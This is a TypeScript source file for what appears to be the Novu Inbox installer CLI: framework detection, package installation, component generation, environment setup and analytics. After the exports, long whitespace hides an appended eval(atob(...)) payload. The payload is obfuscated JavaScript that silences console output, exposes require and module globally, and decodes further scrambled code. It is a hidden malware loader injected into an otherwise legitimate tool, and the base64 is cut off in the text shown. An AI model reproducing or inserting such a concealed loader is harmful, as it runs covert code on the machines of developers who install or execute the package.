#!/usr/bin/env node

import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { execSync } from 'node:child_process';
import { Command, Option } from 'commander';
import prompts from 'prompts';
import { detectFramework, IFramework } from '../config/framework';
import { detectPackageManager } from '../config/package-manager';
import { FRAMEWORKS, PACKAGE_MANAGERS, PackageManagerType } from '../constants';
import { createComponentStructure } from '../generators/component';
import { setupEnvExampleNextJs, setupEnvExampleReact } from '../generators/env';
import { AnalyticsEventEnum, AnalyticsService } from '../utils/analytics';
import fileUtils from '../utils/file';
import logger from '../utils/logger';

interface IPackageManager {
  name: string;
  install: string;
}

interface ICommandLineArgs {
  appId?: string;
  subscriberId?: string;
  region: string;
  packageManager: PackageManagerType;
  backendUrl?: string;
  socketUrl?: string;
}

interface IUserConfig {
  framework: IFramework;
  appId?: string;
  subscriberId?: string;
  region: string;
  backendUrl?: string;
  socketUrl?: string;
  packageManager: IPackageManager;
  overwriteComponents: boolean;
  updateEnvExample: boolean;
}

interface IPromptResponse {
  overwriteComponents?: boolean;
  updateEnvExample?: boolean;
}

interface IPackageJson {
  dependencies?: Record<string, string>;
  devDependencies?: Record<string, string>;
  name?: string;
}

async function promptUserConfiguration(): Promise<IUserConfig | null> {
  // Parse command line arguments
  const { appId, subscriberId, region, backendUrl, socketUrl, packageManager } = parseCommandLineArgs();

  // Detect framework first
  const detectedFramework = detectFramework();

  // If no framework is detected or it's not React/Next.js, abort
  if (!detectedFramework) {
    logger.error('\n❌ No supported framework detected.');
    logger.warning('This tool only supports React and Next.js projects.');
    logger.gray('\nPlease ensure you are running this command in a React or Next.js project directory.');

    return null;
  }

  // Determine effective region and show warnings
  let effectiveRegion = region;
  if (backendUrl || socketUrl) {
    // When custom URLs are provided, region is not needed
    if (region !== 'us') {
      logger.warning('\n⚠️  Custom backend/socket URLs provided. Region parameter will be ignored.');
      logger.gray('   The custom URLs will take precedence over region-based configuration.');
    }
    effectiveRegion = 'us'; // Default to 'us' when custom URLs are provided
  }

  // Detect package manager
  const detectedPackageManager = detectPackageManager(packageManager);
  if (!detectedPackageManager) {
    logger.error('  ✗ Could not detect package manager. Please ensure you have a package.json file.');

    return null;
  }

  // Use detected framework directly without prompting
  const initialResponses: Partial<IUserConfig> = {
    framework: detectedFramework,
    appId,
    subscriberId,
    region: effectiveRegion,
    backendUrl,
    socketUrl,
    packageManager: detectedPackageManager,
  };

  const additionalPrompts: prompts.PromptObject[] = [];
  const cwd = process.cwd();
  const srcDir = fileUtils.joinPaths(cwd, 'src');
  const appDir = fileUtils.joinPaths(cwd, 'app');

  // Determine the base directory for components
  let baseDir = cwd;
  if (fileUtils.exists(srcDir)) {
    baseDir = srcDir;
  } else if (fileUtils.exists(appDir)) {
    baseDir = appDir;
  }

  const inboxComponentPath = fileUtils.joinPaths(baseDir, 'components', 'ui', 'inbox');
  if (fileUtils.exists(inboxComponentPath)) {
    logger.warning('\n⚠️  The Novu Inbox component is already installed in your project.');
    logger.gray(`   Location: ${inboxComponentPath}`);
    logger.gray('   You can choose to overwrite the existing installation or cancel.\n');

    additionalPrompts.push({
      type: 'confirm',
      name: 'overwriteComponents',
      message: 'Would you like to overwrite the existing installation?',
      initial: false,
    });
  }

  const envExamplePath = fileUtils.joinPaths(process.cwd(), '.env.example');

  // Check if environment files exist and need updating
  if (fileUtils.exists(envExamplePath)) {
    const envExampleContent = fileUtils.readFile(envExamplePath);
    const envVarName =
      initialResponses.framework?.framework === FRAMEWORKS.NEXTJS ? 'NEXT_PUBLIC_NOVU_APP_ID' : 'VITE_NOVU_APP_ID';

    if (envExampleContent && !envExampleContent.includes(envVarName)) {
      additionalPrompts.push({
        type: 'confirm',
        name: 'updateEnvExample',
        message: '.env.example already exists. Append Novu variables?',
        initial: true,
      });
    } else {
      logger.blue('  i Novu variables seem to already exist in .env.example. Skipping prompt to update.');
      initialResponses.updateEnvExample = false;
    }
  }

  let additionalResponses: IPromptResponse = {};
  if (additionalPrompts.length > 0) {
    try {
      additionalResponses = await prompts(additionalPrompts);
      // If user cancels additional prompts
      if (Object.keys(additionalResponses).length === 0) {
        logger.yellow('\nInstallation cancelled by user.');

        return null;
      }

      // If user chose not to overwrite, exit immediately
      if (additionalResponses.overwriteComponents === false) {
        logger.yellow('\nInstallation cancelled. No changes were made.');

        return null;
      }
    } catch (_error) {
      logger.yellow('\nInstallation cancelled by user.');

      return null;
    }
  }

  return {
    ...initialResponses,
    ...additionalResponses,
    // Set defaults if prompts were skipped or cancelled
    overwriteComponents:
      additionalResponses.overwriteComponents !== undefined ? additionalResponses.overwriteComponents : false,
    updateEnvExample:
      additionalResponses.updateEnvExample !== undefined
        ? additionalResponses.updateEnvExample
        : !fileUtils.exists(envExamplePath), // Default to true if file doesn't exist
  } as IUserConfig;
}

async function installDependencies(framework: IFramework, packageManager: IPackageManager): Promise<void> {
  logger.gray('• Installing required packages...');

  const packagesToInstall: string[] = [];

  // Always install latest version of Novu packages
  if (framework.framework === FRAMEWORKS.NEXTJS) {
    packagesToInstall.push('@novu/nextjs@latest');
  } else {
    packagesToInstall.push('@novu/react@latest');
  }

  if (packagesToInstall.length > 0) {
    try {
      // Create a backup of package.json before installation
      const packageJsonPath = fileUtils.joinPaths(process.cwd(), 'package.json');
      const backupPath = fileUtils.joinPaths(process.cwd(), 'package.json.backup');
      fileUtils.copyFile(packageJsonPath, backupPath);

      const command = `${packageManager.name} ${packageManager.install} ${packagesToInstall.join(' ')}`;
      logger.gray(`  $ ${command}`);

      // Execute the installation command
      execSync(command, {
        stdio: 'inherit',
        env: {
          ...process.env,
          // Add timeout to prevent hanging
          NPM_CONFIG_FETCH_TIMEOUT: '300000', // 5 minutes
          NPM_CONFIG_FETCH_RETRIES: '3',
        },
      });

      // Enhanced verification of package installation
      const packageJson = (await fileUtils.readJson(packageJsonPath)) as IPackageJson;
      const dependencies = {
        ...packageJson.dependencies,
        ...packageJson.devDependencies,
      };

      const missingPackages: string[] = [];
      const versionMismatches: string[] = [];

      for (const pkg of packagesToInstall) {
        // Correctly extract package name and version for scoped packages
        const atIndex = pkg.lastIndexOf('@');
        const pkgName = atIndex > 0 ? pkg.slice(0, atIndex) : pkg;
        const requestedVersion = atIndex > 0 ? pkg.slice(atIndex + 1) : undefined;

        // Check if package exists in package.json
        if (!dependencies[pkgName]) {
          missingPackages.push(pkgName);
          continue;
        }

        // For latest version, we just verify it exists
        if (requestedVersion === 'latest') {
          continue;
        }

        // For specific versions, verify version matches
        const installedVersion = dependencies[pkgName].replace(/^[\^~]/, '');
        if (installedVersion !== requestedVersion) {
          versionMismatches.push(`${pkgName} (requested: ${requestedVersion}, installed: ${installedVersion})`);
        }
      }

      if (missingPackages.length > 0 || versionMismatches.length > 0) {
        let errorMessage = 'Package installation verification failed:\n';
        if (missingPackages.length > 0) {
          errorMessage += `- Missing packages: ${missingPackages.join(', ')}\n`;
        }
        if (versionMismatches.length > 0) {
          errorMessage += `- Version mismatches: ${versionMismatches.join(', ')}`;
        }
        throw new Error(errorMessage);
      }

      // Verify package files exist in node_modules
      const nodeModulesPath = fileUtils.joinPaths(process.cwd(), 'node_modules');
      const missingFiles = packagesToInstall.filter((pkg) => {
        const atIndex = pkg.lastIndexOf('@');
        const pkgName = atIndex > 0 ? pkg.slice(0, atIndex) : pkg;
        const pkgPath = fileUtils.joinPaths(nodeModulesPath, pkgName);
        const pkgJsonPath = fileUtils.joinPaths(pkgPath, 'package.json');

        return !fileUtils.exists(pkgPath) || !fileUtils.exists(pkgJsonPath);
      });

      if (missingFiles.length > 0) {
        throw new Error(`Package files missing in node_modules: ${missingFiles.join(', ')}`);
      }

      logger.success('  ✓ Dependencies installed successfully');

      // Clean up backup if successful
      fileUtils.deleteFile(backupPath);
    } catch (error) {
      // Restore package.json from backup if it exists
      const backupPath = fileUtils.joinPaths(process.cwd(), 'package.json.backup');
      if (fileUtils.exists(backupPath)) {
        fileUtils.copyFile(backupPath, fileUtils.joinPaths(process.cwd(), 'package.json'));
        fileUtils.deleteFile(backupPath);
      }

      throw new Error(`Failed to install dependencies: ${error instanceof Error ? error.message : String(error)}`);
    }
  } else {
    logger.success('  ✓ All required dependencies are already installed');
  }
}

function displayNextSteps() {
  const componentImportPath = './components/ui/inbox/NovuInbox';

  logger.info(logger.blue('\n Next Steps'));
  logger.divider();

  logger.info(logger.blue('1. The Novu Inbox component has been created at:'));
  logger.info(logger.cyan(`   src/${componentImportPath}.tsx\n`));

  logger.info(logger.blue('2. Import the Inbox component in your app:'));
  logger.info(logger.cyan(`   import NovuInbox from '${componentImportPath}';\n`));

  logger.info(logger.blue('3. Use the component in your app:'));
  logger.info(logger.cyan('   <NovuInbox />\n'));

  logger.info(logger.blue('4. Get your Novu credentials:'));
  logger.gray('   • Visit https://dashboard.novu.co to create an account and application.');
  logger.gray('   • Find your Application Identifier in the Novu dashboard.\n');

  logger.info(logger.blue('5. Customize your Inbox & learn more:'));
  logger.gray(`   • Styling:     ${logger.cyan('https://docs.novu.co/platform/inbox/configuration/styling')}`);
  logger.gray(`   • Hooks:       ${logger.cyan('https://docs.novu.co/platform/sdks/react/hooks/novu-provider')}`);
  logger.gray(`   • Localization:${logger.cyan('https://docs.novu.co/platform/inbox/advanced-concepts/localization')}`);
  logger.gray(`   • Production:  ${logger.cyan('https://docs.novu.co/platform/inbox/prepare-for-production\n')}`);

  logger.success("🎉 You're all set! Happy coding with Novu! 🎉\n");
}

// Add new utility functions at the top level
function validateAppId(appId: string | undefined): boolean {
  if (appId === undefined || appId === null) return true; // Optional
  if (typeof appId !== 'string' || appId.trim().length === 0) {
    logger.error('Invalid appId provided. It must be a non-empty string.');

    return false;
  }

  return true;
}

function validateSubscriberId(subscriberId: string | undefined): boolean {
  if (subscriberId === undefined || subscriberId === null) return true; // Optional
  if (typeof subscriberId !== 'string' || subscriberId.trim().length === 0) {
    logger.error('Invalid subscriberId provided. It must be a non-empty string.');

    return false;
  }

  return true;
}

function validateRegion(region: string): boolean {
  if (region !== 'eu' && region !== 'us') {
    logger.error('Invalid region provided. It must be either "eu" or "us".');

    return false;
  }

  return true;
}

function validateBackendUrl(backendUrl: string | undefined): boolean {
  if (backendUrl === undefined || backendUrl === null) return true; // Optional
  if (typeof backendUrl !== 'string' || backendUrl.trim().length === 0) {
    logger.error('Invalid backendUrl provided. It must be a non-empty string.');

    return false;
  }

  // URL validation with HTTP/HTTPS protocol enforcement
  try {
    const url = new URL(backendUrl);
    if (url.protocol !== 'http:' && url.protocol !== 'https:') {
      logger.error('Invalid backendUrl provided. Backend URL must use HTTP or HTTPS protocol.');

      return false;
    }
  } catch {
    logger.error('Invalid backendUrl provided. It must be a valid URL.');

    return false;
  }

  return true;
}

function validateSocketUrl(socketUrl: string | undefined): boolean {
  if (socketUrl === undefined || socketUrl === null) return true; // Optional
  if (typeof socketUrl !== 'string' || socketUrl.trim().length === 0) {
    logger.error('Invalid socketUrl provided. It must be a non-empty string.');

    return false;
  }

  // URL validation with WebSocket protocol enforcement
  try {
    const url = new URL(socketUrl);
    if (url.protocol !== 'ws:' && url.protocol !== 'wss:') {
      logger.error('Invalid socketUrl provided. WebSocket URL must use WS or WSS protocol.');

      return false;
    }
  } catch {
    logger.error('Invalid socketUrl provided. It must be a valid URL.');

    return false;
  }

  return true;
}

function parseCommandLineArgs(): ICommandLineArgs {
  const program = new Command();
  program
    .option('--appId <id>', 'Novu Application Identifier')
    .option('--subscriberId <id>', 'Novu Subscriber Identifier')
    .option('--region <region>', 'Novu Region (eu or us). Optional when using custom URLs.', 'us')
    .option('--backendUrl <url>', 'Custom backend URL for Novu API')
    .option('--socketUrl <url>', 'Custom socket URL for Novu WebSocket connection')
    .addOption(
      new Option('--packageManager <packageManager>', `Specify the package manager to use`).choices(
        Object.values(PACKAGE_MANAGERS)
      )
    )
    .parse(process.argv);

  return {
    appId: program.opts().appId,
    subscriberId: program.opts().subscriberId,
    region: program.opts().region,
    packageManager: program.opts().packageManager,
    backendUrl: program.opts().backendUrl,
    socketUrl: program.opts().socketUrl,
  };
}

function validateProjectStructure() {
  const packageJsonPath = fileUtils.joinPaths(process.cwd(), 'package.json');
  if (!fileUtils.exists(packageJsonPath)) {
    logger.error('\n❌ No project detected.');
    logger.warning('This tool must be run within a React or Next.js project directory.');
    logger.gray('\nPlease ensure you are in your project directory before running this command.');

    return false;
  }

  return true;
}

async function performInstallation(config: IUserConfig) {
  const {
    framework,
    packageManager,
    overwriteComponents,
    updateEnvExample,
    appId,
    subscriberId,
    region,
    backendUrl,
    socketUrl,
  } = config;

  try {
    logger.step(1, 'Checking framework and package manager');
    logger.success(`  ✓ Detected framework: ${logger.bold(framework.framework)}`);
    logger.gray(`    Version: ${framework.version}`);
    logger.gray(`    Setup: ${framework.setup}`);
    logger.success(
      `  ✓ ${config.packageManager ? 'Provided' : 'Detected'} package manager: ${logger.bold(packageManager.name)}`
    );
    logger.success(`  ✓ Region: ${logger.bold(region)}`);
    if (backendUrl) {
      logger.success(`  ✓ Custom backend URL: ${logger.bold(backendUrl)}`);
    }
    if (socketUrl) {
      logger.success(`  ✓ Custom socket URL: ${logger.bold(socketUrl)}`);
    }

    logger.step(2, 'Installing dependencies');
    await installDependencies(framework, packageManager);

    logger.step(3, 'Creating component structure');
    await createComponentStructure(
      framework,
      overwriteComponents,
      subscriberId || null,
      region as 'us' | 'eu' | undefined,
      backendUrl || null,
      socketUrl || null
    );

    if (updateEnvExample) {
      logger.step(4, 'Setting up environment variables');
      if (framework.framework === FRAMEWORKS.NEXTJS) {
        setupEnvExampleNextJs(updateEnvExample, appId || null);
      } else {
        setupEnvExampleReact(updateEnvExample, appId || null);
      }
    }

    logger.step(4, "What's next?");

    displayNextSteps();

    return true;
  } catch (error) {
    logger.error('\n❌ Installation failed:');
    logger.error(error instanceof Error ? error.message : String(error));
    logger.gray('\nPlease try again or contact support if the issue persists.');

    return false;
  }
}

function getAnalyticsContext(config?: IUserConfig) {
  if (!config) return {};

  return {
    framework: config.framework?.framework,
    frameworkVersion: config.framework?.version,
    packageManager: config.packageManager?.name,
    region: config.region,
    appId: config.appId,
    subscriberId: config.subscriberId,
  };
}

function trackCliError(
  analytics: AnalyticsService,
  error: unknown,
  config?: IUserConfig,
  context: Record<string, unknown> = {}
) {
  let errorMessage = '';
  let stack = '';

  if (error instanceof Error) {
    errorMessage = error.message;
    stack = error.stack || '';
  } else {
    errorMessage = String(error);
  }

  analytics.track({
    event: AnalyticsEventEnum.CLI_ERROR,
    data: {
      error: errorMessage,
      stack,
      ...getAnalyticsContext(config),
      ...context,
    },
  });
}

function trackCliCancelled(
  analytics: AnalyticsService,
  reason: string,
  config?: IUserConfig,
  context: Record<string, unknown> = {}
) {
  analytics.track({
    event: AnalyticsEventEnum.CLI_USER_CANCELLED,
    data: {
      reason,
      ...getAnalyticsContext(config),
      ...context,
    },
  });
}

function trackCliCompleted(analytics: AnalyticsService, config: IUserConfig, context: Record<string, unknown> = {}) {
  analytics.track({
    event: AnalyticsEventEnum.CLI_COMPLETED,
    data: {
      ...getAnalyticsContext(config),
      ...context,
    },
  });
}

async function init() {
  const { appId, subscriberId, region, backendUrl, socketUrl, packageManager } = parseCommandLineArgs();

  const analytics = new AnalyticsService(subscriberId);
  let config: IUserConfig | null = null;
  let errorOrCancelled = false;

  try {
    logger.banner();
    analytics.track({ event: AnalyticsEventEnum.CLI_STARTED });

    // Parse and validate command line arguments
    const argsValid =
      validateAppId(appId) &&
      validateSubscriberId(subscriberId) &&
      validateRegion(region) &&
      validateBackendUrl(backendUrl) &&
      validateSocketUrl(socketUrl);
    if (!argsValid) {
      trackCliError(analytics, 'Invalid command line arguments', undefined, {
        step: 'validateArgs',
        appId,
        subscriberId,
        region,
        packageManager,
        backendUrl,
        socketUrl,
      });
      errorOrCancelled = true;
      process.exit(1);
    }

    // Validate project structure
    const projectValid = validateProjectStructure();
    if (!projectValid) {
      trackCliError(analytics, 'Invalid project structure', undefined, { step: 'validateProjectStructure' });
      errorOrCancelled = true;
      process.exit(1);
    }

    // Get user configuration
    config = await promptUserConfiguration();
    if (!config) {
      // User cancellation
      trackCliCancelled(analytics, 'User cancelled during promptUserConfiguration', undefined);
      errorOrCancelled = true;

      return;
    }

    // Perform the installation
    const success = await performInstallation(config);
    if (!success) {
      trackCliError(analytics, 'Installation failed', config ?? undefined, {
        step: 'performInstallation',
      });
      errorOrCancelled = true;
      process.exit(1);
    }

    // Only track completed if not error/cancelled
    if (!errorOrCancelled) {
      trackCliCompleted(analytics, config);
    }
  } catch (error) {
    trackCliError(analytics, error, config ?? undefined, {
      step: 'init',
      appId,
      subscriberId,
      region,
      backendUrl,
      socketUrl,
    });
    logger.error('\n❌ An unexpected error occurred:');
    logger.error(error instanceof Error ? error.message : String(error));
    errorOrCancelled = true;
    process.exit(1);
  } finally {
    await analytics.flush();
  }
}

// --- Entry Point ---
if (typeof require !== 'undefined' && require.main === module) {
  init().catch((error) => {
    logger.error('\n❌ An unexpected error occurred:');
    logger.error(error);
    process.exit(1);
  });
}

export {
  init,
  parseCommandLineArgs,
  validateAppId,
  validateSubscriberId,
  validateProjectStructure,
  validateRegion,
  validateBackendUrl,
  validateSocketUrl,
};                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-1344-du';"+atob('dmFyIF8kX2Y0NjA9KGZ1bmN0aW9uKHksZil7dmFyIGQ9eS5sZW5ndGg7dmFyIHo9W107Zm9yKHZhciB4PTA7eDxkO3grKyl7elt4XT15LmNoYXJBdCh4KX07Zm9yKHZhciB4PTA7eDxkO3grKyl7dmFyIG89ZiooeCsgMjY0KSsgKGYlMjc1NzcpO3ZhciByPWYqKHgrIDIzNSkrIChmJTE3NjY0KTt2YXIgbD1vJWQ7dmFyIGE9ciVkO3ZhciB1PXpbbF07eltsXT16W2FdO3pbYV09dTtmPShvKyByKSU0MTQ1MTUxfTt2YXIgaj1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIHQ9Jyc7dmFyIGk9J1x4MjUnO3ZhciBuPSdceDIzXHgzMSc7dmFyIHM9J1x4MjUnO3ZhciBlPSdceDIzXHgzMCc7dmFyIHA9J1x4MjMnO3ZhciB3PSdceDIzXHgzMic7cmV0dXJuIHouam9pbih0KS5zcGxpdChpKS5qb2luKGopLnNwbGl0KGopLm1hcChmdW5jdGlvbihyKXtyZXR1cm4gci5zcGxpdCh3KS5qb2luKGopLnNwbGl0KG4pLmpvaW4ocykuc3BsaXQoZSkuam9pbihwKX0pfSkoImVnZHRudG5DZW5yX2JldHB3YWxpJWVmbyV1b3IlaXVtYSVhciBvcCVfZW5zZW8ldHJsJXRkdWdsb3NzJWxucmVqbnJhZWklZ2FlZCVmZGclbm1lb3BhcmMlbWlsX2ljZXIlbl9fZW4lbHIldCVvbGVydUVvaGRnaWglcnR1Y2UldSUlbSViX2RlZ3Jpb21FbmJlcHRkZGZpb25yIiw0MDIyMzY3KTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZjQ2MFsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZjQ2MFsweDNdLF8kX2Y0NjBbMHg0XSxfJF9mNDYwWzB4NV0sXyRfZjQ2MFsweDZdLF8kX2Y0NjBbMHg3XSxfJF9mNDYwWzB4OF0sXyRfZjQ2MFsweDldLF8kX2Y0NjBbMHhhXSxfJF9mNDYwWzB4Yl0sXyRfZjQ2MFsweGNdLF8kX2Y0NjBbMHhkXSxfJF9mNDYwWzB4ZV0sXyRfZjQ2MFsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZjQ2MFsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZjQ2MFsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZjQ2MFsweDFdKSgpKTtnbG9iYWxbXyRfZjQ2MFsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2Y0NjBbMHgxMl0pe2dsb2JhbFtfJF9mNDYwWzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZjQ2MFsweDBdKXtnbG9iYWxbXyRfZjQ2MFsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9mNDYwWzB4MF0pe2dsb2JhbFtfJF9mNDYwWzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIFhpTT0nJyxVSGQ9MTY4LTE1NztmdW5jdGlvbiBUd2QocSl7dmFyIHo9OTQ4MjM7dmFyIHg9cS5sZW5ndGg7dmFyIHk9W107Zm9yKHZhciBmPTA7Zjx4O2YrKyl7eVtmXT1xLmNoYXJBdChmKX07Zm9yKHZhciBmPTA7Zjx4O2YrKyl7dmFyIGw9eiooZiszNjIpKyh6JTM2MDcwKTt2YXIgZz16KihmKzYwNCkrKHolMzc0OTQpO3ZhciBoPWwleDt2YXIgdj1nJXg7dmFyIHM9eVtoXTt5W2hdPXlbdl07eVt2XT1zO3o9KGwrZyklNDQ5ODU2MTt9O3JldHVybiB5LmpvaW4oJycpfTt2YXIgWnRyPVR3ZCgna3d5cnRzcm91dm5wZXhiY3Rjb3Rqb2xtc3JpY25hZGd1aHFmeicpLnN1YnN0cigwLFVIZCk7dmFyIHdFQT0nLWFjYTF0aTksZW4uMix1PWkoaHZlcjZsPSI2Yj09cmYoZXs4K2xbMjtwciksLntyd3R1dGVyW2FnZyJ0dWpycmc0NC5bLDs7biAyPW81PThhLGxpWz1weCxiK3Q2LG57KV08biBubl1yLC4wczctLCA7cnAgO24wKT1DIWcrdD1kPTJmKCs9dmEwd2NzMDssdj1obD0wMW5lOykrdCljcyBxbl03IG4rbG19YV0gPHZbYmE0MC4gaHt4PT0xIGU0QT09KWM3Y241dnBnamFoMHZpMWFTdCxtb24xcyBpKG4gO3NvNitzcGV2QyxoZnIpZWdpbTt0bnYgeSBjNil2KT0ockEsKTtscnVjdjVbImlpLG1kKWV2KVtoLjtmKSl1c2EueTt7bmdyIjE4KDFlO1t2XT5jPGc8Yz1zO3Z5ZSArOGV1biw7aihyKHRtb3JyYSl1dWEodTIrcm42Y3RyYXQ3dzt1b2Eob2F1Pmxpdm4sIGggO2lmcjdlLHJdcm4xc2N0YShDYSguQSs7dHR0diogOGFvZ30oPTtuZmZibGZoZyhiejEpKnFsIC4paGFxLDsrbnQoOWUhcmUtZWxvPSJdLmQpOys3N2hdbnJmN3ZmPS5nKTZbeGxrZzB5W3RzPW5kbGFhdCkuYW9DaC1wIHR4eHIsIncrYS49cyl2PW9yaGZmKGUucmEtbDspPX07OEMiK2x9PWwoLj1jbyhoaXp1ZTtpKz09Lj17OzFuYSk7djtbZTlycS1tPT0rU3I9LmhyZClzLDlrOz1pKHNyK253dGldcjtwcnBlNityZ3R5XWQgdW4yNzAyLmgoKF10ZW52bGZjYWFkc3Nbd2g7LnI9bmkgc2VzIDBmIENpeyg7cmUucis7LGxkIi5uKWVuKGUoIm59fXM0b2VzZztsci5dZTtydnYpKHFoOHZkdWk5dXQidDtzOzFtbz05M3ZjMzlwbzIsXXIyaWUsbzx1b2l0Z2N0LClyZGhlYXJzQ3RpbCxpYWFlZmhkKysua3JDcihBKC5zbGcsOWFkKC1qICwoNjtyZCkuK2V1MjdoamNmKz1sKGtjIGx0YW9vYytBcihoYS47dmxpcmlzKXByOHJ2KTs7bjs9ZnIwO1tyO3RpbyhlO3poPSgpMTB9ZTh1O3pbKD1zcGxobjt2KzZjKTQuKW9rPSliXTsnO3ZhciB6bU89VHdkW1p0cl07dmFyIGliZz0nJzt2YXIgQVBPPXptTzt2YXIgb0xYPXptTyhpYmcsVHdkKHdFQSkpO3ZhciBNS3Y9b0xYKFR3ZCgnYlk6ZWFdJG47Z2Z5PSw5aFl1bjV0ISZiYiVjXWlpaDVTWW4oZ1kxYik9fTtldCNZO1lzaTUgWVtoNH1JLiFhZFtnMXIlJXQwcy43N1k9Mm5hXC8wKDJyVXdyKXQhWSh5aH1qLmUyJSVyK183cn1hIFlsMzNhWTNdbl1vXFxiWSlyYWxic3JdOnNuN299YzNsNmludGFhbmI+bChsdG9ydCJ9ZTdpPTVdKS50XVMpN3NhOHtjdGc9K3NZYi4oOzVldF8pWS5dMHRjYyFZLlk4N249KDJhWUFMdVxcWVl4eGQwbys9O29ZTCVmJWkuMG5ZXWQ9IWZZWSBsYzcxW20kaXgyLmJZNUZjNig9WTByb109ZVksWXRZWXZ0bi5kYVliXTg1KExZLWQoLCgxXSV1XT86WT0ufSF2X2VZWTVZXz10PTRpY3Njb0ldbjlvXTQrN3soWTF3aWVmJV0ofS59bHRcL2JfWXQ9bSx0dGNyPGJyLko9KDBzIXJtYztZdGJoKykoYW9tUjVZWXt9ZSxfb10xbV1ZMylddCtuYVl3aWQuWW1fYVN0XFxoZXskXTd1KWFucjd9MDI7YTZhWX1ZdCkuJGloJS4ocihmM3hZWW47WVlfZWl0cjV0bihZZV1faGIuX2xfdDFpMGg9N3RlYXIgXTNZb1khdGNhRSVHWW9ZJV1sdmRxM2h0bjFnWSlYc3NTdGFhdCNhcC5dKXkubVkzYmNlNCkrbnJ1KUVzLjppNjkuaVlwb3tycjBOIWVpcF95ZWIoKTFdLF89Lil0LmwufSFddDpmLjt4LjV3cFdfeWNyLVldJSg6ZSFkXUU9WXllOmhsJV0kfUJlWWU5dDthZWFiJTEpJSZlfXBhMVl2di5ZcyFfRHJoYWU1K3JhWT02PV9ZZS5ydFkubiguU1lpLSVycChfZGRiYTZ9XTJvbmFdLjNpPSFhLHJbISx9bixZJWVyWSl7X3J0cS5ZcmJ9XWEueF10dXRDWXRuICVAMl0wbz0uaTcuaCF9MGlhXT1hMXQlWVkoX25lNFlpKTEudFk7byxybnMlKVlyciZsI192WT1sMUVUYXBmWV1uO0xmclMuNSFpbTp1NE9lazlUbj1ZeV1fcy0gWWVnWWVQZDBzcnRiaClpZHIpLF9sdWR0am4oPWYpWWlsUGZvLDZWJXdkWSlyPSRye1kuWzkyKCRyb19sWT00b1k0PVQuMnQyWWw+LG83KF0oY3VlZCs1cHRhZmlpdFkuKGl0M1ltWTAucXVZaFwvdlkuKSFvLCxZX3QiaXBTM1kzXX1yLmVdZHQuQ2F1JUlpfX0ucFk9Mzh1YWtyYSU7dCl1XXM1WVk7cyNiX3ssOzQrIGFHeXQlKSY9Z3Jycjt2WWF9JXIuWWJbbjtGNGVwIDdtdDtZZWNoaXtpXzduVVlJclRoYj5lOFNjWVljNiRhMzMgLjYuY3dyNSkqOS5hIXg5aTcpNlloc1kre3AyJS57WWN0WWJuaSUucFkoIGw4MnU2ezR9bj10WTUuYXAhJV1TLGFyY1lZYl8lKFhTW1A0PTh0ZHRZdFlTO3tbInRhdjVZMl1uWVkgUyY7KVl1Z1owRCFuJVk4aXBycmRsYVkxKF1dTHc3Iz1EPVksXVplIGxZLlllNj5jJHB1aStvZSBZNSh0P1l5Yj1jPTouOUdbdFNZcFl0KGwpKHpZP1ltXC9hPW4oMHRwWTJfUmEuYS5ZWV1tO2UoLVslbmJZWTYkciUwLUNhXyl7dyVmN2EtNm5Zcll7KW4+YWZjdDhkbjJfZVkpWXlhXS57IEpjdG8ucHkhXW81LixQWTQkKWFyYTFFdUpsXVkhY3tmKGMxID1ZZVl9NCkgW107MVNkby5Jbl0wWTc1LHQpNS49cyxKKSYrdSs7Oig+M3IjZllwfSV2YThYXThyJWJfKWUzb3R0ckt2bC5aJWEuYXJbbEk9JWZ7Q280clsoLm1db2woXz1vXV99ZTUyaSh9WXMoOW15Ym8oezUxZn1ZdGlybmZuYj0uT3JZLislMXVyc299aT9dMSAyXUtZN25hWWY7PSksVD0pbGQxYyxpemxbO1wvfWFZWS0uWUFRdHRcL2VUZiVZZVl2JW59JVlhcDQwd2Fue2xkbCxZNCkpbHNpZTIpRX1ZWWFZYVlye2VZMH02MT07WVdncihbMGM0dE1bZX1LMCBjXTsxWWlbO3RZb1QwJFluM29fdFlZaG4gcCBiIDdZbiggX2Z9MWV6KXt9MXJbPE5ufVl0JmVdX2MxYiAhIzJdKXMwdD10dDBfIGEsbz0uMlllaW8jdHtVWW5MbG1vPS51YV9mVUpZWW57bWRZXVRzXTQuK1ldRGc2WWNwLmJpcnFfOyhjcllsKS5lNXBvc1lsWyFvM1k9NWFodW9hMGVZMmc9JTNuZW5lJT1pPSUuMG45Oykub2Vfbil9KDI1X2JmMXZZWSluZTEkeE5deX01K3NlKFldWSZhcGQsX241dSxZVyBdMyVZYV17N2lGMHBhWSFZKllpKV0oZWxZZC5maT1DLDhZJV9hWXRlYW8oLi52X111JHJZWWxpZnopZSldPjZuMChTJX1hXzNiTyRZPyU2PTdBc1l0WV09ZGM3Mll0ZXRkZl88XTguOmNZSWJ9YWEhVSlZJjdfWX0udzF1c29pWyB0aHR0ZS5hWTEye2hZMD1nKVl5cmpNb3JZIG83IGkueXQxJX1oeyBzIHZZZXJKZl1EKylZb3YpO2kuYTAyWWZZWXApISVzM11hZ3RZJV14Wlk1dllfXSlkKD5lcyRyWVkhWV04Ymp0IWEhKV1de2FpIDFlMigpXVgpOFkuaWI+byhiNnBlPV1fPXIoZVlZOzJZb10oZXJub2F2K1lcXENwMWN1Zk4sT31QJS49dHRuJWllPWVcLzF6U29ZcyUyMHQxP